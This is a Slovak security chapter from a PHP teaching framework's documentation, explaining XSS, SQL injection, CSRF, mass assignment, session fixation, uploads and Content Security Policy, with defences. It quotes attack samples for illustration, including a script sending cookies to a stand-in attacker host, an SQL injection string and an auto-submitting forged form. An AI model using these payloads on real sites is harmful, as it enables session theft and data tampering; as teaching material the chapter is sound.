# Bezpečnosť

Webová aplikácia je dostupná komukoľvek, preto musí počítať s tým, že niektorí používatelia budú posielať úmyselne upravené žiadosti. Framework niektoré
útoky sťažuje, ale za bezpečnosť aplikácie je zodpovedný vývojár. V tejto kapitole sú zhrnuté najdôležitejšie zásady.

Možno si hovoríte, že semestrálnu prácu nikto napádať nebude. Bezpečnosť však nie je doplnok, ktorý sa pridá na konci, ale spôsob, akým sa píše
každý riadok kódu. Väčšina zraniteľností nevzniká zložitými trikmi, ale obyčajnou nepozornosťou: zabudnutým ošetrením výpisu, SQL dopytom
poskladaným z reťazcov alebo chýbajúcou kontrolou vlastníka záznamu. Práve tieto chyby sa každoročne objavujú v rebríčku
[OWASP Top 10](https://owasp.org/www-project-top-ten/) najčastejších rizík webových aplikácií. A návyky, ktoré si osvojíte teraz, si
prenesiete do praxe.

V tejto kapitole sa dozviete:

- ako fungujú najčastejšie útoky na webové aplikácie (XSS, SQL injection, CSRF, _mass assignment_, _session fixation_) a ako sa im brániť,
- čo pre bezpečnosť robí framework Vaííčko a čo musíte zabezpečiť sami,
- ako skontrolovať aplikáciu pred jej odovzdaním (kontrolný zoznam na konci kapitoly).

> __Základné pravidlo:__ Všetko, čo prichádza od používateľa (GET a POST parametre, cookies, nahrané súbory, HTTP hlavičky), môže obsahovať čokoľvek.
> Nikdy tomu slepo neverte.

Prakticky všetky útoky v tejto kapitole majú spoločnú príčinu: __dáta od používateľa sa dostanú do kontextu, kde sa interpretujú ako kód__ –
do HTML stránky (XSS), do SQL príkazu (SQL injection) alebo do súboru, ktorý server spustí (nahrávanie súborov). Obrana je preto vždy podobná:
dáta pred vložením do iného kontextu správne ošetriť, alebo ich odovzdať oddelene od kódu.

## XSS (Cross-Site Scripting)

Ak aplikácia vypíše text od používateľa do HTML stránky bez úpravy, útočník môže do stránky vložiť vlastný JavaScript, ktorý sa spustí v prehliadači
iných používateľov (napr. príspevok s textom `<script>...</script>`).

Ako by taký útok vyzeral? Útočník pridá do diskusie príspevok s textom:

```html
Pekný článok!<script>new Image().src = 'https://utocnik.example/?c=' + document.cookie;</script>
```

Ak pohľad vypíše text príspevku bez úpravy (`<?= $post->getText() ?>`), prehliadač každého návštevníka diskusie skript spustí, akoby bol
súčasťou aplikácie. Skript môže odoslať útočníkovi cookies (vrátane identifikátora session, s ktorým sa útočník prihlási ako obeť), meniť obsah
stránky, alebo v mene prihláseného používateľa odosielať žiadosti. Rozlišujú sa dva hlavné typy XSS:

- __Uložené (_stored_) XSS__ – škodlivý kód sa uloží do databázy (príspevok, komentár, meno v profile) a spustí sa každému, kto si stránku zobrazí.
- __Odrazené (_reflected_) XSS__ – škodlivý kód je súčasťou URL adresy (napr. `?search=<script>...`) a aplikácia ho „odrazí“ späť do stránky,
  napr. vo vete _„Výsledky pre: ...“_. Útočník musí obeť nalákať na kliknutie na pripravený odkaz.

__Ochrana:__ Každý text, ktorý pochádza od používateľa (aj ten, ktorý je uložený v databáze), vypisujte v pohľade cez funkciu `e()`. Funkcia je
dostupná v celej aplikácii a nahradí znaky so špeciálnym významom v HTML (`<`, `>`, `&`, `"`, `'`) ich HTML entitami, takže sa zobrazia ako text
a prehliadač ich nevykoná. Hodnotu `null` vypíše ako prázdny reťazec:

```php
<p><?= e($post->getText()) ?></p>
<input type="text" name="title" value="<?= e($title) ?>">
```

Funkcia `e()` je skratkou pre PHP funkciu `htmlspecialchars()` s bezpečnými nastaveniami (ošetrenie jednoduchých aj dvojitých úvodzoviek,
kódovanie UTF-8). Text útočníka z predchádzajúceho príkladu sa po ošetrení dostane do HTML ako `&lt;script&gt;...`, takže ho prehliadač
zobrazí ako obyčajný text a nespustí. Ošetrenie úvodzoviek je dôležité najmä pri výpise do hodnôt atribútov – bez neho by hodnota
`" onfocus="alert(1)` „vyskočila“ z atribútu `value` a pridala do značky vlastný atribút s JavaScriptom.

> __Zásada:__ Ošetruje sa pri __výpise__, nie pri ukladaní. Do databázy ukladajte text presne tak, ako ho používateľ zadal, a funkciu `e()`
> použite v pohľade. Ten istý text totiž môžete neskôr potrebovať v inom kontexte (JSON, e-mail, export do CSV), kde by HTML entity prekážali.

Funkcia `e()` nestačí v týchto situáciách:

* __URL adresa od používateľa__ (napr. odkaz na web v profile) – hodnota `javascript:alert(1)` je po ošetrení stále platný odkaz, ktorý spustí JavaScript.
  Pred uložením overte, že adresa začína `http://` alebo `https://`.
* __Dáta vložené do JavaScriptu__ – dáta pre JavaScript odovzdávajte cez atribúty `data-` (pozri [JavaScript a AJAX](29-JavaScript-a-AJAX.md)), alebo
  pomocou funkcie `json_encode()` s príznakmi `JSON_HEX_TAG | JSON_HEX_AMP | JSON_HEX_APOS | JSON_HEX_QUOT`.

> __Pozor!__ Funkciu `e()` nepoužívajte na HTML kód, ktorý zámerne vytvorila aplikácia, napr. na premennú `$contentHTML` v rozložení. Zobrazil by sa
> ako text so značkami.

### Kontrola pohľadov nástrojom

Zabudnuté `e()` v jednom z desiatok pohľadov sa ľahko prehliadne. Skript `tools/check-views.php` prejde všetky pohľady v adresári `App/Views`
a vypíše každý výpis – skratku `<?= ... ?>` aj príkazy `echo` a `print` –, ktorý nie je ošetrený funkciou `e()`:

```bash
docker compose exec web php tools/check-views.php
```

```text
/var/www/html/App/Views/Post/detail.view.php:12: <?= $post->getText() ?>

1 unescaped value(s) found. Print values with e(), e.g. <?= e($post->getText()) ?>.
```

Skript číta výraz po častiach (tokenoch PHP), nie len jeho začiatok. Časti spojené operátorom `.`, obe vetvy podmienky `? :` a obe strany
operátora `??` kontroluje samostatne, takže napr. `<?= e($title) . $raw ?>` nahlási kvôli premennej `$raw`. Za bezpečné považuje len hodnoty
ošetrené funkciou `e()` (aj `nl2br(e(...))`), hodnoty, ktoré vytvára framework (`$link->url()`, `$link->asset()`, `$csrf->field()`,
`$contentHTML`), textové a číselné konštanty bez premenných, konštanty tried a pretypovanie na číslo `(int)`. URL adresy z `$link->url()`
a `$link->asset()` neobsahujú úvodzovky ani znaky `<` a `>` – framework ich zakóduje (napr. medzeru ako `%20`), takže ich možno vložiť do
atribútu `href` alebo `src` aj vtedy, keď cesta obsahuje názov súboru od používateľa. Ak je výpis bezpečný z iného
dôvodu (napr. HTML, ktoré zostavil váš kód z ošetrených hodnôt), označte ho komentárom `/* safe */`: `<?= $html /* safe */ ?>`. Robte to len
vtedy, ak ste si naozaj istí, že hodnota neobsahuje dáta od používateľa. Skript kontroluje aj automatický test frameworku na GitHube
(_GitHub Actions_) pri každom odoslaní zmien.

> __Pozor!__ Skript je len pomocník, ktorý nájde najčastejšiu chybu – zabudnuté `e()`. __Nedokazuje, že v aplikácii nie je XSS.__ Nevie,
> kam sa hodnota vypisuje: `e()` stačí v texte stránky a v atribúte v úvodzovkách, ale nie v kóde JavaScriptu, v atribúte bez úvodzoviek ani
> v odkaze `href` s adresou od používateľa (`javascript:...`, pozri vyššie). Nekontroluje ani výpis cez `printf()` či HTML zostavené
> v kontroléri. Ak skript nič nenahlási, ešte stále platia pravidlá z tejto kapitoly.

## SQL Injection

Ak hodnotu od používateľa vložíte priamo do textu SQL príkazu, útočník môže zmeniť význam príkazu a napr. získať alebo zmazať dáta.

```php
// ZLE – nikdy takto!
$posts = Post::getAll("`text` LIKE '%" . $request->value('search') . "%'");

// SPRÁVNE – hodnota sa posiela ako parameter
$posts = Post::getAll('`text` LIKE ?', ['%' . $request->getString('search') . '%']);
```

Prečo je prvý zápis nebezpečný? Predstavte si, že používateľ do vyhľadávania zadá text `' OR '1'='1`. Spojením reťazcov vznikne podmienka:

```sql
`text` LIKE '%' OR '1'='1%'
```

Apostrof v zadanom texte ukončil reťazec a zvyšok sa stal súčasťou SQL príkazu. Podmienka je teraz pravdivá pre každý riadok. Pri vyhľadávaní to
„len“ zobrazí všetky záznamy, no rovnakým spôsobom sa dá v prihlasovacom formulári obísť kontrola hesla, alebo pomocou `UNION SELECT` čítať
dáta z iných tabuliek (napr. hashe hesiel z tabuľky `users`).

Pri parametrizovanom dopyte (_prepared statement_) sa SQL príkaz s otáznikmi a hodnoty odovzdávajú __oddelene__. Hodnoty sa do príkazu
dostanú vždy len ako dáta, nikdy ako jeho súčasť – buď ich databáza doplní až po analýze príkazu, alebo ich (ako vo Vaííčku, kde má PDO zapnuté
emulované prepared statements) knižnica PDO pred odoslaním správne ošetrí. Apostrof v hodnote je preto len obyčajný znak, ktorý sa
hľadá v texte. Vy sa o žiadne ošetrovanie starať nemusíte – stačí hodnoty nevkladať do SQL príkazu ručne. Framework Vaííčko parametre podporuje vo všetkých metódach modelu, ktoré prijímajú podmienku (`getAll()`, `getCount()`,
`getAllRelated()`) aj v metóde `executeRawSQL()`.

__Ochrana:__ Hodnoty od používateľa posielajte vždy ako parametre (znak `?` v podmienke). Parameter `orderBy` metódy `getAll()` sa ako parameter
poslať nedá (databáza nedovoľuje použiť `?` namiesto názvu stĺpca). Framework ho preto kontroluje sám: povolí len názvy stĺpcov tabuľky
s `ASC` alebo `DESC` a `RAND()`, inak vyhodí výnimku. Ak má používateľ možnosť zvoliť zoradenie, aj tak mu neponúkajte názvy stĺpcov
databázy, ale vlastné hodnoty, ktoré preložíte podľa zoznamu:

```php
$allowed = ['newest' => '`id` desc', 'oldest' => '`id` asc', 'text' => '`text` asc'];
$orderBy = $allowed[$request->getString('sort')] ?? $allowed['newest'];
$posts = Post::getAll(orderBy: $orderBy);
```

## Zmena dát metódou GET a CSRF

Akcie, ktoré menia dáta (uloženie, zmazanie a pod.), vykonávajte len metódou _POST_. Označte ich atribútom `#[AllowedMethods('POST')]`, pri inej
metóde framework vráti chybu _405_ (pozri [Spracovanie formulárov](20-Spracovanie-formulárov.md#obmedzenie-http-metódy-akcie)). Odkaz
(metóda _GET_) môže otvoriť aj iná stránka – stačí, aby na ňom používateľ klikol (`<a href="http://localhost/?c=post&a=delete&id=5">`),
alebo aby ho cudzia stránka sama presmerovala. Prehliadač pri takom prechode pošle cookie session, napriek nastaveniu `SameSite=Lax`.

Iná stránka však môže prehliadač prinútiť odoslať aj formulár metódou _POST_. Ak by prehliadač k žiadosti pripojil cookie so _session_,
aplikácia by ju vykonala v mene prihláseného používateľa. Tento útok sa nazýva __CSRF__ (_Cross-Site Request Forgery_). Moderné prehliadače
cookie s nastavením `SameSite=Lax` (framework ho cookie session nastavuje) k žiadosti _POST_ z cudzej stránky nepripoja, na to sa však nedá
spoliehať: staršie prehliadače `SameSite` nepoznajú a útok môže prísť aj zo stránky na rovnakej doméne (napr. iná študentská aplikácia na tom
istom serveri). Hlavnou ochranou je preto CSRF token.

Priebeh útoku si predstavte takto: používateľ je prihlásený vo vašej aplikácii a v inej záložke otvorí stránku útočníka. Tá obsahuje skrytý
formulár, ktorý JavaScript ihneď odošle na vašu aplikáciu:

```html
<form id="f" method="post" action="http://localhost/?c=post&a=delete">
    <input type="hidden" name="id" value="5">
</form>
<script>document.getElementById('f').submit();</script>
```

```mermaid
sequenceDiagram
    participant P as Prehliadač obete
    participant U as Stránka útočníka
    participant S as Vaša aplikácia
    participant DB as Databáza
    P->>S: prihlásenie, prehliadač dostane cookie PHPSESSID
    P->>U: obeť otvorí stránku útočníka
    U-->>P: HTML so skrytým formulárom
    P->>S: POST ?c=post&a=delete, id=5 (+ cookie PHPSESSID)
    S->>DB: session patrí prihlásenému používateľovi – DELETE príspevku 5
    S-->>P: odpoveď (útočník ju ani nepotrebuje vidieť)
```

Aplikácia nemá ako rozoznať, že žiadosť neodoslal používateľ vedome – prišla z jeho prehliadača aj s jeho cookie. Kontrola metódy _POST_ ani
autorizácia tu nepomôžu, pretože žiadosť je z pohľadu servera úplne legitímna.

> __Poznámka:__ Moderné prehliadače k žiadostiam, ktoré iná stránka odošle metódou _POST_, často nepripoja cookies bez atribútu `SameSite`
> (správajú sa, akoby mali hodnotu `Lax`). To útok sťažuje, ale nespoliehajte sa na to – správanie sa líši medzi prehliadačmi a ich verziami.
> Vlastným cookies nastavte atribút `SameSite` explicitne, metóde `setCookie()` stačí odovzdať pole volieb, napr.
> `$response->setCookie('theme', $theme, ['expires' => time() + 3600, 'httponly' => true, 'samesite' => 'Lax'])`
> (pozri [Session a cookies](22-Session-a-cookies.md)).

__Ochrana:__ Každý formulár, ktorý mení dáta, musí obsahovať náhodný token uložený v _session_, ktorý iná stránka nepozná. Útočník síce
dokáže prinútiť prehliadač odoslať formulár, ale nedokáže si prečítať obsah vašej stránky (zabraňuje tomu pravidlo _Same-Origin Policy_
v prehliadači), a teda ani token, ktorý je v nej. Žiadosť bez správneho tokenu aplikácia odmietne.

Framework Vaííčko túto ochranu obsahuje a je __štandardne zapnutá__ (parameter `csrfProtection: true` v `Configuration::framework()`). Každá
žiadosť s metódou _POST_, _PUT_, _PATCH_ alebo _DELETE_ musí obsahovať platný token, inak framework akciu nespustí a vráti chybu
_403 - Forbidden_ (_„Invalid or missing CSRF token...“_). Žiadosti _GET_, _HEAD_ a _OPTIONS_ sa nekontrolujú – preto je také dôležité, aby
akcie meniace dáta prijímali len metódu _POST_.

Vy sa musíte postarať len o to, aby token v žiadosti bol. Vo všetkých pohľadoch aj rozloženiach je dostupná premenná `$csrf` (inštancia triedy
`Framework\Http\Csrf`). Do každého formulára s `method="post"` pridajte:

```php
<?php /** @var \Framework\Http\Csrf $csrf */ ?>
<form method="post" action="<?= $link->url('post.delete') ?>">
    <?= $csrf->field() ?>
    <input type="hidden" name="id" value="<?= e($post->getId()) ?>">
    <button type="submit" class="btn btn-danger">Zmazať</button>
</form>
```

Volanie `$csrf->field()` vloží skryté pole `<input type="hidden" name="_token" value="...">`. Akcia token kontrolovať nemusí, framework to urobí
sám ešte pred jej spustením.

Žiadosti odoslané z JavaScriptu funkciou `fetch()` posielajú token v HTTP hlavičke `X-CSRF-Token`. Rozloženie stránky obsahuje
`<?= $csrf->meta() ?>` (značku `<meta name="csrf-token" content="...">`) a súbor `public/js/script.js` funkciu `csrfToken()`, ktorá token z tejto
značky prečíta:

```javascript
fetch(url, {
    method: 'POST',
    headers: {'Content-Type': 'application/json', 'X-CSRF-Token': csrfToken()},
    body: JSON.stringify(data)
});
```

Podrobnosti sú v článku [JavaScript a AJAX](29-JavaScript-a-AJAX.md).

Ďalšie vlastnosti ochrany:

- Token je viazaný na _session_. Po prihlásení sa vygeneruje nový. Ak bola stránka otvorená príliš dlho a session medzitým vypršala, odoslanie
  formulára skončí chybou 403 – stačí stránku obnoviť.
- Ak je žiadosť väčšia ako limit PHP `post_max_size` (napr. príliš veľký nahrávaný súbor), PHP zahodí všetky odoslané dáta vrátane tokenu.
  Framework vtedy namiesto zavádzajúcej chyby 403 vráti chybu _413 - Payload Too Large_ s vysvetlením.
- Ak akciu volajú iné aplikácie, a nie stránky vašej aplikácie (napr. _webhook_ platobnej brány), tieto aplikácie token nepoznajú. Kontrolu pre
  takú akciu vypnete prekrytím metódy `requiresCsrfToken()` v kontroléri – akciu však potom musíte zabezpečiť inak (napr. tajným kľúčom):

```php
public function requiresCsrfToken(string $action): bool
{
    return $action !== 'webhook';
}
```

> __Pozor!__ Ochranu je možné vypnúť pre celú aplikáciu nastavením `csrfProtection: false`. Nerobte to len preto, aby „fungoval“ formulár
> bez tokenu – správnym riešením je doplniť do formulára `<?= $csrf->field() ?>`.

## Autorizácia a identifikátory v URL adrese

Ak akcia pracuje so záznamom podľa parametra `id`, používateľ môže v URL adrese zmeniť `id` a pokúsiť sa upraviť alebo zmazať cudzí záznam.

__Ochrana:__ V každej akcii, ktorá pracuje s existujúcim záznamom, overte, či k nemu má používateľ prístup – v akcii pomocnou metódou
`requireOwner()` (pozri [Spracovanie formulárov](20-Spracovanie-formulárov.md#kontrolér)), alebo v metóde `authorize()` (pozri [Autorizácia](26-Autorizácia.md)). Skrytie tlačidiel v pohľade
nestačí.

Framework vám pomáha zásadou _secure by default_: predvolená metóda `authorize()` v `BaseController` povoľuje akcie len prihláseným
používateľom. Ak na autorizáciu v kontroléri zabudnete, nebude prístupný anonymným návštevníkom. Verejné kontroléry a akcie treba povoliť
explicitne. Kontrolu vlastníka záznamu či roly však za vás framework neurobí.

## Prehľad akcií aplikácie

Každá verejná metóda kontroléra s návratovým typom `Response` je akcia, ktorú ktokoľvek zavolá cez URL adresu. Skript `tools/routes.php`
vypíše všetky akcie aplikácie na jednom mieste, s URL adresou a povolenými HTTP metódami:

```bash
docker compose exec web php tools/routes.php
```

```text
URL                Action                     HTTP methods
?c=auth&a=logout   AuthController::logout()   POST
?c=post            PostController::index()    any
?c=post&a=delete   PostController::delete()   any           !
...
```

Hodnota _any_ znamená, že akcia nemá atribút `#[AllowedMethods(...)]` a prijme akúkoľvek metódu. Znak `!` upozorňuje na akciu, ktorá prijme
_GET_, hoci jej názov naznačuje zmenu dát (`save`, `delete`, `logout` a pod.) – doplňte jej `#[AllowedMethods('POST')]`. Upozornenie je len
odhad podľa názvu. Prezrite si celý zoznam: nie je v ňom metóda, ktorá mala byť pomocná (`private`)? Skript nevie, či akcia vyžaduje
prihlásenie, to rozhoduje až metóda `authorize()` pri behu aplikácie.

## Hromadné priradenie atribútov

Metóda `setFromRequest()` nastaví atribúty modelu podľa parametrov žiadosti. Útočník môže do žiadosti pridať aj parametre, ktoré vo formulári nie sú,
napr. `role=admin` alebo `userId=...`, a zmeniť tak atribúty, ktoré meniť nemá (útok _mass assignment_).

__Ochrana:__ Framework preto vyžaduje zoznam povolených atribútov (parameter `modelRequireFillable` v `Configuration::framework()` je
štandardne `true`). Zoznam uvediete
v modeli v statickom atribúte `$fillable`, alebo ho pošlete ako druhý parameter metódy `setFromRequest()`. Primárny kľúč metóda nenastaví nikdy.
Podrobnosti sú v článku [Ukladanie modelu do DB](16-Ukladanie-modelu-do-DB.md). Citlivé atribúty (autor, rola, cena a pod.) do zoznamu nikdy
nezaraďujte a nastavujte ich v kontroléri sami.

## Heslá

* Heslá nikdy neukladajte v čitateľnej podobe. Ukladajte len ich _hash_ vytvorený funkciou `password_hash()` a overujte ich funkciou `password_verify()`.
* Nepoužívajte funkcie `md5()` ani `sha1()`, na hashovanie hesiel nie sú vhodné.
* Pri neúspešnom prihlásení neprezrádzajte, či bol zlý login alebo heslo.
* Parametre s heslom označte atribútom `#[\SensitiveParameter]`, aby sa heslo pri chybe nezobrazilo vo výpise zásobníka volaní
  (pozri [Autentifikácia](25-Autentifikácia.md#overovanie-používateľov-z-databázy)).
* Obmedzte počet pokusov o prihlásenie, inak útočník môže heslá skúšať automaticky. Framework po 5 neúspešných pokusoch prihlásenie na 5 minút
  zablokuje (pozri [Autentifikácia](25-Autentifikácia.md#ochrana-proti-hádaniu-hesla)).
* Na verejnom serveri nesmú zostať účty so známym heslom. Šablóna aplikácie vytvára vzorového používateľa _admin_/_admin_
  (skript `docker/sql/02-data.sql`). Pred nasadením ho odstráňte alebo mu nastavte silné heslo. Po prihlásení s heslom rovnakým ako login
  aplikácia zobrazí varovanie.
* Heslá k databáze a iné tajné údaje (API kľúče) nepíšte do kódu a necommitujte ich do gitu. Patria do súboru `.env` v koreni projektu, ktorý
  je v `.gitignore` (v gite je len šablóna `.env.example`). Na serveri vždy použite iné heslá, ako sú v `.env.example`. Podrobnosti sú v článku
  [Práca s Dockerom a databázou](02-Práca-s-Dockerom-a-databázou.md).

Hash je jednosmerný – z uloženého hashu sa pôvodné heslo nedá vypočítať. Funkcia `password_hash()` navyše ku každému heslu pridá náhodnú soľ
a používa zámerne pomalý algoritmus, takže ani pri úniku databázy útočník nemôže rýchlo vyskúšať milióny hesiel. Funkcie `md5()` a `sha1()`
sú naopak navrhnuté tak, aby boli čo najrýchlejšie, a pre bežné heslá existujú hotové tabuľky ich hashov. Princíp je podrobnejšie vysvetlený
a príklad je v článku [Autentifikácia](25-Autentifikácia.md).

## Session

Po prihlásení je vhodné zmeniť identifikátor _session_, aby útočník nemohol použiť identifikátor, ktorý získal ešte pred prihlásením (útok _session
fixation_). Útok funguje tak, že útočník najskôr sám navštívi aplikáciu a získa platný identifikátor session. Ten potom podstrčí obeti (napr.
cez zraniteľnosť na inej subdoméne alebo na zdieľanom počítači). Keď sa obeť prihlási, prihlásenie sa zapíše do session s identifikátorom, ktorý
útočník pozná – a útočník je zrazu prihlásený ako obeť. Ak sa pri prihlásení vygeneruje nový identifikátor, starý stratí platnosť a útok zlyhá.

Framework sa o to stará sám: trieda `SessionAuthenticator` po úspešnom overení mena a hesla zavolá metódu `Session::regenerateId()` (ktorá
použije PHP funkciu `session_regenerate_id(true)`) a až potom uloží identitu do session. Ak svoj autentifikátor odvodíte od triedy
`SessionAuthenticator` (ako `DummyAuthenticator` alebo `DbAuthenticator` z kapitoly [Autentifikácia](25-Autentifikácia.md)), ochranu máte
automaticky. Ak by ste písali úplne vlastnú implementáciu rozhrania `IAuthenticator`, nezabudnite po prihlásení zavolať
`$app->getSession()->regenerateId()` sami.

Session prihláseného používateľa by tiež nemala platiť donekonečna. Ak si niekto zabudne odhlásiť počítač v učebni, ďalší človek by inak mohol
pokračovať v jeho mene. Framework preto session po hodine nečinnosti (parameter `sessionIdleTimeout` v `Configuration::framework()`, v sekundách)
zahodí, vygeneruje nový identifikátor a používateľovi pri ďalšej návšteve oznámi, že bol odhlásený. Pri aplikáciách s citlivými údajmi
nastavte kratší čas, napr. `sessionIdleTimeout: 900` (15 minút). Hodnota `0` limit vypne.

## Presmerovanie na adresu od používateľa (open redirect)

Ak aplikácia presmeruje na adresu z URL parametra alebo z formulára (`?back=...`), útočník môže rozposlať odkaz, ktorý vedie na vašu aplikáciu,
ale používateľa presmeruje na jeho stránku, napr. na kópiu prihlasovacieho formulára. Na adresy od používateľa preto používajte metódu
`redirectLocal()`, ktorá presmeruje len v rámci aplikácie, a na návrat na predchádzajúcu stránku metódu `redirectBack()` (pozri
[Presmerovanie akcie](10-Presmerovanie-akcie.md#presmerovanie-späť-a-na-adresu-od-používateľa)). Rovnako sa správa aj návrat na pôvodnú
stránku po prihlásení (`redirectToIntended()`).

## Nahrávanie súborov

Nahraný súbor môže byť napr. PHP skript, ktorý by sa po otvorení jeho URL adresy na serveri spustil. Typ súboru preto zisťujte z jeho obsahu, ukladajte
ho pod vlastným náhodným názvom a s príponou podľa zisteného typu. Presne to robí metóda `UploadedFile::storeSafely()`, ktorá typ overí podľa
obsahu (predvolene povolí len obrázky JPEG, PNG, GIF a WebP) a súbor uloží pod náhodným názvom:

```php
$post->setImage($file->storeSafely(Configuration::UPLOAD_DIR));
```

Ako druhá vrstva ochrany slúži súbor `public/uploads/.htaccess`, ktorý v adresári s nahranými súbormi vypína PHP a zakazuje prístup k súborom
s nebezpečnými príponami (`.php`, `.html`, `.svg`, `.js` a pod.). Podrobnosti sú v článku [Nahrávanie súborov](21-Nahrávanie-súborov.md).

## Zobrazovanie chýb

Detaily chýb (súbor, riadok, zásobník volaní, SQL dopyty) pomáhajú pri vývoji, ale útočníkovi prezrádzajú informácie o aplikácii. Detaily
zapína premenná `APP_DEBUG` v súbore `.env`. Pri vývoji je `true`, na serveri nastavte:

```dotenv
APP_DEBUG=false
```

Kód aplikácie pri nasadení meniť nemusíte, mení sa len súbor `.env` na serveri. Ak premenná `APP_DEBUG` chýba alebo má neplatnú hodnotu,
detaily sa nezobrazujú. Pravidlo platí od načítania konfigurácie až po vykreslenie odpovede: aj chyba pri štarte (napr. chybná konfigurácia)
zobrazí na serveri len všeobecnú správu. Detaily chýb 500 sa vždy zapíšu do logu web servera, kde ich nájdete vy, ale nie návštevník stránky.
Skontrolujte tiež, že parameter `showSqlQuery` v `App/Configuration.php` je `false`.

## Ďalšie vrstvy ochrany

Predchádzajúce časti opisujú pravidlá, ktoré musí dodržiavať každá aplikácia. Nasledujúce ochrany sú ďalšie vrstvy: zmiernia následky, ak by
niektoré z pravidiel zlyhalo (napr. zabudnuté `e()`), alebo sa týkajú nasadenia aplikácie na server. Framework ich má pripravené, väčšinou
v nich netreba nič meniť.

### Content Security Policy

Ako ďalšiu, voliteľnú vrstvu ochrany proti XSS môže framework s HTML stránkami posielať HTTP hlavičku _Content-Security-Policy_ (CSP). Ňou
prehliadaču oznamuje, odkiaľ smie stránka načítať skripty, štýly, obrázky a ďalšie zdroje. Aj keby sa útočníkovi podarilo vložiť do stránky vlastný
skript, prehliadač ho nespustí.

Šablóna aplikácie CSP __zapína v režime „len hlásenie“__ (pozri nižšie): parameter `contentSecurityPolicy` v metóde `framework()` súboru
`App/Configuration.php` obsahuje vzorové pravidlá, ktoré povoľujú len vlastné skripty a štýly, Bootstrap z CDN a mapu z OpenStreetMap
na stránke Kontakt:

```php
contentSecurityPolicy: "default-src 'self'; "
    . "script-src 'self' https://cdn.jsdelivr.net/npm/bootstrap@5.3.2/; "
    . "style-src 'self' https://cdn.jsdelivr.net/npm/bootstrap@5.3.2/; "
    . "font-src 'self'; "
    . "img-src 'self' data: https:; "
    . "frame-src https://www.openstreetmap.org; "
    . "object-src 'none'; base-uri 'self'; form-action 'self'",
```

Pri CDN je povolená len cesta k Bootstrapu (`.../npm/bootstrap@5.3.2/`), nie celý server `cdn.jsdelivr.net`. To CDN totiž poskytuje
súbory z akéhokoľvek balíka npm aj repozitára na GitHube – aj z útočníkovho. Ak by bol povolený celý server, útočník by do stránky vložil
`<script src="https://cdn.jsdelivr.net/gh/utocnik/...">` a CSP by ho nezastavila.

Ak vo svojej aplikácii použijete ďalší server (iné CDN, fonty, vložené video), doplňte ho do príslušného pravidla. Hodnota `null` ochranu
úplne vypne.

Hlavička sa posiela len s odpoveďami, ktoré zobrazujú pohľad (metóda `html()`). Odpovede vo formáte JSON a presmerovania ju neobsahujú.

#### Režim „len hlásenie“ a vynútenie pravidiel

Zapnutá CSP môže fungovať v dvoch režimoch, ktoré určuje parameter `contentSecurityPolicyReportOnly`:

| Hodnota | Hlavička | Správanie prehliadača |
|---|---|---|
| `true` (predvolené) | `Content-Security-Policy-Report-Only` | Nič neblokuje, porušenie pravidiel len vypíše do konzoly vo vývojárskych nástrojoch (F12) s označením `[Report Only]`. |
| `false` | `Content-Security-Policy` | Zdroje, ktoré porušujú pravidlá, zablokuje. Stránka je skutočne chránená. |

Odporúčame postupovať takto: aplikáciu od začiatku píšte tak, aby pravidlá neporušovala (JavaScript a štýly len v samostatných súboroch).
Počas vývoja majte otvorenú konzolu prehliadača (F12) a opravte všetko, čo nahlási ako `[Report Only] Refused to ...`. Pred odovzdaním
prejdite všetky stránky aplikácie, a keď už žiadne hlásenia nie sú, nastavte `contentSecurityPolicyReportOnly` na `false`:

```php
contentSecurityPolicyReportOnly: false, // pravidlá sa vynucujú
```

#### Čo vzorové pravidlá zakazujú

Vzorové pravidlá majú na vývoj aplikácie tieto dôsledky (v režime „len hlásenie“ sa uvedené situácie len hlásia v konzole, po vynútení
pravidiel prestanú fungovať):

| Čo je zakázané | Riešenie |
|---|---|
| JavaScript priamo v HTML: `<script>...</script>`, atribúty `onclick="..."`, `onsubmit="..."` a pod., odkazy `href="javascript:..."` | JavaScript píšte do súborov v `public/js` a udalosti obsluhujte cez `addEventListener()`. |
| Štýly priamo v HTML: atribút `style="..."` a značka `<style>` | Štýly píšte do súborov v `public/css`, prípadne použite triedy Bootstrapu. |
| Skripty a štýly z iných serverov alebo iných balíkov ako Bootstrap | Doplňte do `script-src`, resp. `style-src` čo najpresnejšiu adresu (pri CDN cestu k balíku, napr. `https://cdn.jsdelivr.net/npm/chart.js@4.4.1/`). |
| Obrázky z iných serverov cez nezabezpečený protokol `http://` | Použite adresu `https://` (tie sú povolené), alebo obrázok uložte do `public/images`. |
| Fonty z iných serverov (napr. Google Fonts, ikony Bootstrap Icons z CDN) | Doplňte direktívu `font-src`, napr. `font-src 'self' https://cdn.jsdelivr.net/npm/bootstrap-icons@1.11.3/`. |
| Vložené stránky z iných serverov (`<iframe>`, napr. YouTube, mapy) | Doplňte direktívu `frame-src`, napr. `frame-src https://www.youtube.com`. |
| Volania `fetch()` na iné servery | Doplňte direktívu `connect-src`, napr. `connect-src 'self' https://api.example.com`. |

Napríklad pre použitie Google Fonts zmeňte v pravidlách šablóny len riadky `style-src` a `font-src`, ostatné nechajte tak, ako sú:

```php
    . "style-src 'self' https://cdn.jsdelivr.net/npm/bootstrap@5.3.2/ https://fonts.googleapis.com; "
    . "font-src 'self' https://fonts.gstatic.com; "
```

Pravidlá vždy upravujte doplnením, nepíšte ich nanovo – ľahko by ste vynechali niektoré z existujúcich (napr. mapu na stránke Kontakt
alebo `form-action`).

> __Tip:__ Porušenie pravidiel nájdete v konzole vo vývojárskych nástrojoch prehliadača (F12) v hlásení „Refused to ... because it violates the
> following Content Security Policy directive: ...“ (v režime „len hlásenie“ s predponou `[Report Only]`). Hlásenie obsahuje aj názov direktívy,
> ktorú treba upraviť.

> __Poznámka:__ Povolenie hodnoty `'unsafe-inline'` v direktíve `script-src` (aby fungoval JavaScript priamo v HTML) má rovnaký účinok, ako keby ste
> ochranu proti XSS vôbec nezapli.

### Ďalšie bezpečnostné hlavičky

Framework pri každej odpovedi posiela aj ďalšie hlavičky, ktoré zapínajú ochrany zabudované v prehliadači. Nemusíte ich nastavovať:

| Hlavička | Čo zabezpečí |
|---|---|
| `X-Content-Type-Options: nosniff` | Prehliadač nehádá typ súboru podľa jeho obsahu. Napríklad nahraný textový súbor so skriptom nespustí ako JavaScript. |
| `X-Frame-Options: SAMEORIGIN` | Cudzí web nemôže zobraziť vaše stránky v rámci (`<iframe>`). Bráni útoku _clickjacking_, pri ktorom útočník prekryje vašu stránku neviditeľnou vrstvou a používateľ nevedomky klikne na tlačidlo vo vašej aplikácii. |
